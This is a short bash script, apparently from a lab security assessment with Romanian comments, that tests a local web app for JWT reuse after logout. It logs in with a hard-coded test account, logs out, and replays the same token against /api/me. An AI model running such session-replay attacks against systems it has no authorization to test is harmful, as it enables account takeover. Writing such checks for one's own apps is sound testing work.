#!/bin/bash

# Atac 4.5 - Insecure JWT Session Management
# Facem login, luam JWT-ul, facem logout si apoi refolosim acelasi JWT.
# Daca /api/me raspunde cu 200 OK dupa logout, tokenul nu a fost invalidat.

BASE_URL="http://127.0.0.1:5000"

EMAIL="aaron@test.com"
PASSWORD="aaaaaaaaaaA1!"

echo "[*] Attack 4.5 - JWT Reuse After Logout"

LOGIN_RESPONSE=$(curl -s -i -X POST "$BASE_URL/api/login" \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\", \"password\":\"$PASSWORD\"}")

if ! echo "$LOGIN_RESPONSE" | grep -q "HTTP/1.1 200 OK"; then
    echo "[-] Login failed."
    echo "$LOGIN_RESPONSE"
    exit 1
fi

TOKEN=$(echo "$LOGIN_RESPONSE" | grep -oE '"token"[[:space:]]*:[[:space:]]*"[^"]+"' | head -n 1 | cut -d '"' -f4)

if [ -z "$TOKEN" ]; then
    echo "[-] Token extraction failed."
    exit 1
fi

curl -s -i -X POST "$BASE_URL/api/logout" \
  -H "Authorization: Bearer $TOKEN" > /dev/null

ME_RESPONSE=$(curl -s -i -X GET "$BASE_URL/api/me" \
  -H "Authorization: Bearer $TOKEN")

echo "$ME_RESPONSE"

if echo "$ME_RESPONSE" | grep -q "HTTP/1.1 200 OK"; then
    echo "[+] Vulnerability confirmed: JWT still works after logout."
else
    echo "[-] JWT was rejected after logout."
fi
